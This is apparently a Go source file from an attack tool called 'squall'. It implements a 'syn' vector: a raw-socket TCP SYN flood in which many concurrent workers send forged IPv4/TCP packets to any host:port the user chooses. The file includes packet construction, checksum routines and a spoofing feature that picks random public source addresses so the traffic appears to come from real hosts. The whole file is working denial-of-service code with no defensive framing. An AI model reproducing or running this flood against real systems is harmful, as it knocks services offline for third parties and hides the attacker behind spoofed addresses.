package attack

import (
	"context"
	"encoding/binary"
	"errors"
	"fmt"
	"math/rand/v2"
	"net"
	"strconv"
	"sync"
	"time"

	"golang.org/x/sys/unix"

	"github.com/giuskywalkerxyz/squall/internal/engine"
)

const (
	// synPacketLen is the size of an IPv4 header (20) plus a TCP header
	// with no options (20).
	synPacketLen = 40
	synTTL       = 64
	synTCPWindow = 64240
)

// synAttacker is the "syn" vector: a raw IPv4 TCP SYN flood. Every packet is
// a complete 40-byte IPv4 + TCP header written to one shared AF_INET raw
// socket with IP_HDRINCL, so source address, ports, sequence number and IP ID
// are all under our control. With Config.Spoof each packet carries a fresh
// random public-looking source address; otherwise the source is
// Config.SourceIP (default 127.0.0.1). Opening the raw socket needs root:
// without it Run returns a "requires root (raw socket)" error before sending
// anything. Packets go out via sendto(2) to sockaddr_in{dst, port 0}; the
// destination port lives in the TCP header.
type synAttacker struct{}

func init() { Register("syn", func() Attacker { return synAttacker{} }) }

// Run implements Attacker.
func (synAttacker) Run(ctx context.Context, cfg Config, col *engine.Collector, lim *engine.Limiter) error {
	dst, dstPort, err := resolveIPv4Target(cfg.Target)
	if err != nil {
		return err
	}
	fixedSrc := [4]byte{127, 0, 0, 1}
	if !cfg.Spoof && cfg.SourceIP != "" {
		src, err := parseIPv4Literal(cfg.SourceIP)
		if err != nil {
			return fmt.Errorf("invalid source IP %q: %w", cfg.SourceIP, err)
		}
		fixedSrc = src
	}

	fd, err := unix.Socket(unix.AF_INET, unix.SOCK_RAW, unix.IPPROTO_RAW)
	if err != nil {
		if errors.Is(err, unix.EPERM) || errors.Is(err, unix.EACCES) {
			return fmt.Errorf("syn vector requires root (raw socket): %w", err)
		}
		return fmt.Errorf("open raw socket: %w", err)
	}
	defer unix.Close(fd)
	if err := unix.SetsockoptInt(fd, unix.IPPROTO_IP, unix.IP_HDRINCL, 1); err != nil {
		return fmt.Errorf("enable IP_HDRINCL: %w", err)
	}
	// A larger send buffer absorbs bursts when the workers outrun the kernel.
	_ = unix.SetsockoptInt(fd, unix.SOL_SOCKET, unix.SO_SNDBUF, 1<<20)

	sa := &unix.SockaddrInet4{Addr: dst}
	workers := effectiveWorkers(cfg)
	var wg sync.WaitGroup
	wg.Add(workers)
	for w := 0; w < workers; w++ {
		go func() {
			defer wg.Done()
			rng := newRand()
			pkt := make([]byte, synPacketLen)
			for {
				if err := lim.Wait(ctx); err != nil {
					return
				}
				if ctx.Err() != nil {
					return
				}
				src := fixedSrc
				if cfg.Spoof {
					src = RandomSourceIPv4(rng)
				}
				sport := uint16(1024 + rng.IntN(65535-1024+1))
				seq := rng.Uint32()
				id := uint16(rng.Uint32())
				buildSYNPacket(pkt, src, dst, sport, dstPort, seq, id)

				err := unix.Sendto(fd, pkt, 0, sa)
				for errors.Is(err, unix.EINTR) {
					err = unix.Sendto(fd, pkt, 0, sa)
				}
				if err != nil {
					if ctx.Err() != nil {
						return
					}
					// Transient send errors (ENOBUFS and friends) are
					// counted but never abort the flood.
					col.AddError()
					if !sleepCtx(ctx, time.Millisecond) {
						return
					}
					continue
				}
				col.AddSent(1, synPacketLen)
			}
		}()
	}
	wg.Wait()
	return nil
}

// BuildSYNPacket returns a fresh 40-byte IPv4 + TCP SYN packet. src and dst
// are IPv4 addresses; id is the IPv4 identification field; seq is the TCP
// sequence number. Both the IPv4 header checksum and the TCP checksum
// (including the IPv4 pseudo-header) are filled in.
func BuildSYNPacket(src, dst [4]byte, srcPort, dstPort uint16, seq uint32, id uint16) []byte {
	pkt := make([]byte, synPacketLen)
	buildSYNPacket(pkt, src, dst, srcPort, dstPort, seq, id)
	return pkt
}

// buildSYNPacket writes the packet into pkt, which must be at least 40 bytes.
// Layout: IPv4 header (20B: 0x45, TOS 0, total length 40, ID, flags DF, TTL
// 64, protocol 6, header checksum, src, dst) followed by the TCP header (20B:
// sport, dport, seq, ack 0, data offset 5, flags SYN, window 64240, checksum,
// urgent 0).
func buildSYNPacket(pkt []byte, src, dst [4]byte, srcPort, dstPort uint16, seq uint32, id uint16) {
	ip := pkt[0:20]
	ip[0] = 0x45
	ip[1] = 0x00
	binary.BigEndian.PutUint16(ip[2:4], synPacketLen)
	binary.BigEndian.PutUint16(ip[4:6], id)
	binary.BigEndian.PutUint16(ip[6:8], 0x4000) // Don't Fragment
	ip[8] = synTTL
	ip[9] = 6 // TCP
	ip[10], ip[11] = 0, 0
	copy(ip[12:16], src[:])
	copy(ip[16:20], dst[:])
	binary.BigEndian.PutUint16(ip[10:12], Checksum(ip))

	tcp := pkt[20:40]
	binary.BigEndian.PutUint16(tcp[0:2], srcPort)
	binary.BigEndian.PutUint16(tcp[2:4], dstPort)
	binary.BigEndian.PutUint32(tcp[4:8], seq)
	binary.BigEndian.PutUint32(tcp[8:12], 0) // ack
	tcp[12] = 5 << 4                         // data offset: 5 words = 20 bytes
	tcp[13] = 0x02                           // SYN
	binary.BigEndian.PutUint16(tcp[14:16], synTCPWindow)
	tcp[16], tcp[17] = 0, 0
	binary.BigEndian.PutUint16(tcp[18:20], 0) // urgent pointer
	binary.BigEndian.PutUint16(tcp[16:18], TCPChecksum(src, dst, tcp))
}

// Checksum computes the RFC 1071 ones'-complement internet checksum of data:
// 16-bit big-endian words are summed, end-around carry is folded in and the
// result is inverted. An odd trailing byte is padded with a zero low byte.
func Checksum(data []byte) uint16 {
	var sum uint32
	for i := 0; i+1 < len(data); i += 2 {
		sum += uint32(data[i])<<8 | uint32(data[i+1])
	}
	if len(data)%2 == 1 {
		sum += uint32(data[len(data)-1]) << 8
	}
	for sum>>16 != 0 {
		sum = sum&0xffff + sum>>16
	}
	return ^uint16(sum)
}

// TCPChecksum returns the TCP checksum of tcpSegment for the IPv4 pseudo-
// header src -> dst (protocol 6). The segment's checksum field (bytes 16:18)
// must be zeroed by the caller before calling.
func TCPChecksum(src, dst [4]byte, tcpSegment []byte) uint16 {
	buf := make([]byte, 12+len(tcpSegment))
	copy(buf[0:4], src[:])
	copy(buf[4:8], dst[:])
	buf[8] = 0
	buf[9] = 6 // TCP
	binary.BigEndian.PutUint16(buf[10:12], uint16(len(tcpSegment)))
	copy(buf[12:], tcpSegment)
	return Checksum(buf)
}

// RandomSourceIPv4 returns a random, public-looking IPv4 source address:
// 0.0.0.0/8, 10/8, 100.64/10, 127/8, 169.254/16, 172.16/12, 192.168/16,
// documentation/benchmark ranges and everything from 224.0.0.0 upwards are
// excluded so spoofed packets look like they come from real hosts. A nil r
// falls back to the global math/rand/v2 generator.
func RandomSourceIPv4(r *rand.Rand) [4]byte {
	for {
		var v uint32
		if r != nil {
			v = r.Uint32()
		} else {
			v = rand.Uint32()
		}
		ip := [4]byte{byte(v >> 24), byte(v >> 16), byte(v >> 8), byte(v)}
		if isPublicIPv4(ip) {
			return ip
		}
	}
}

// isPublicIPv4 reports whether ip is outside the reserved, private,
// loopback, multicast and documentation ranges.
func isPublicIPv4(ip [4]byte) bool {
	a, b, c := ip[0], ip[1], ip[2]
	switch {
	case a == 0, a == 10, a == 127, a >= 224:
		return false
	case a == 100 && b >= 64 && b <= 127: // 100.64.0.0/10 CGNAT
		return false
	case a == 169 && b == 254: // link-local
		return false
	case a == 172 && b >= 16 && b <= 31: // 172.16.0.0/12
		return false
	case a == 192 && b == 168: // 192.168.0.0/16
		return false
	case a == 192 && b == 0 && (c == 0 || c == 2): // 192.0.0.0/24, TEST-NET-1
		return false
	case a == 198 && (b == 18 || b == 19): // benchmarking
		return false
	case a == 198 && b == 51 && c == 100: // TEST-NET-2
		return false
	case a == 203 && b == 0 && c == 113: // TEST-NET-3
		return false
	}
	return true
}

// parseIPv4Literal parses a dotted-quad IPv4 address.
func parseIPv4Literal(s string) ([4]byte, error) {
	var out [4]byte
	ip := net.ParseIP(s)
	if ip == nil {
		return out, errors.New("not an IPv4 address")
	}
	v4 := ip.To4()
	if v4 == nil {
		return out, errors.New("not an IPv4 address")
	}
	copy(out[:], v4)
	return out, nil
}

// resolveIPv4Target parses a host:port target for the syn vector and
// resolves hostnames to IPv4. IPv6-only targets are rejected because the raw
// socket is AF_INET.
func resolveIPv4Target(target string) ([4]byte, uint16, error) {
	var dst [4]byte
	host, portStr, err := net.SplitHostPort(target)
	if err != nil {
		return dst, 0, fmt.Errorf("target %q must be host:port: %w", target, err)
	}
	port, err := strconv.Atoi(portStr)
	if err != nil || port < 1 || port > 65535 {
		return dst, 0, fmt.Errorf("invalid port %q in target %q", portStr, target)
	}
	if host == "" {
		return dst, 0, fmt.Errorf("target %q has no host", target)
	}
	var ip net.IP
	if parsed := net.ParseIP(host); parsed != nil {
		ip = parsed
	} else {
		addr, err := net.ResolveIPAddr("ip4", host)
		if err != nil {
			return dst, 0, fmt.Errorf("resolve %q to IPv4: %w", host, err)
		}
		ip = addr.IP
	}
	v4 := ip.To4()
	if v4 == nil {
		return dst, 0, fmt.Errorf("target %q is IPv6 (%s); only IPv4 is supported", target, ip)
	}
	copy(dst[:], v4)
	return dst, uint16(port), nil
}
